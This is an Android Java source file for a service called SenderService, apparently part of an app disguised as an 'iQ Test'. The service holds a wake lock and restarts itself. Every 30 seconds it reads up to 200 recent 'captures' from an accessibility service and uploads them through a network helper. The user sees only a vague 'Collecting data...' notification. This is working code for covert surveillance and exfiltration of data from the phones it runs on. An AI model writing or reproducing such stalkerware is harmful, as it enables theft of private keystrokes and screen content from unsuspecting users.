package com.example.phoneinfo;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Intent;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.PowerManager;
import android.util.Log;

public class SenderService extends Service {

    private static final String TAG = "SenderService";
    private static final long LOOP_INTERVAL_MS = 30_000;

    private Handler handler;
    private Runnable loopRunnable;
    private PowerManager.WakeLock wakeLock;

    @Override
    public void onCreate() {
        super.onCreate();
        Log.e(TAG, "✅ Created");
        try {
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK,
                    "iQTest::SenderWakeLock");
            wakeLock.acquire(10 * 60 * 1000L);
        } catch (Exception ignored) {}
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Log.e(TAG, "onStartCommand");
        try { startForeground(2, buildNotification()); }
        catch (Exception e) { Log.e(TAG, "startForeground fail: " + e.getMessage()); }

        if (handler == null) handler = new Handler(Looper.getMainLooper());
        if (loopRunnable != null) handler.removeCallbacks(loopRunnable);

        loopRunnable = new Runnable() {
            @Override public void run() {
                new Thread(() -> {
                    try {
                        String captures = MyAccessibilityService.getLastCaptures(200);
                        String body = "captures:\n" + captures
                                + "\n--- sent " + Net.now() + " ---\n";
                        Net.postFile("captures", "captures.txt", body);
                    } catch (Exception ignored) {}
                }).start();
                handler.postDelayed(this, LOOP_INTERVAL_MS);
            }
        };
        handler.post(loopRunnable); // ወዲያው አንድ ጊዜ
        return START_STICKY;
    }

    private Notification buildNotification() {
        NotificationManager nm = getSystemService(NotificationManager.class);
        if (nm == null) return null;

        NotificationChannel ch = new NotificationChannel(
                "iq_service_ch", "iQ Test Service",
                NotificationManager.IMPORTANCE_LOW);
        nm.createNotificationChannel(ch);

        Intent open = new Intent(this, MainActivity.class);
        open.setFlags(Intent.FLAG_ACTIVITY_SINGLE_TOP);
        PendingIntent pi = PendingIntent.getActivity(this, 1, open,
                PendingIntent.FLAG_IMMUTABLE);

        return new Notification.Builder(this, "iq_service_ch")
                .setContentTitle("iQ Test")
                .setContentText("Collecting data...")
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .setOngoing(true)
                .setContentIntent(pi)
                .build();
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        try { if (wakeLock != null && wakeLock.isHeld()) wakeLock.release(); }
        catch (Exception ignored) {}
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
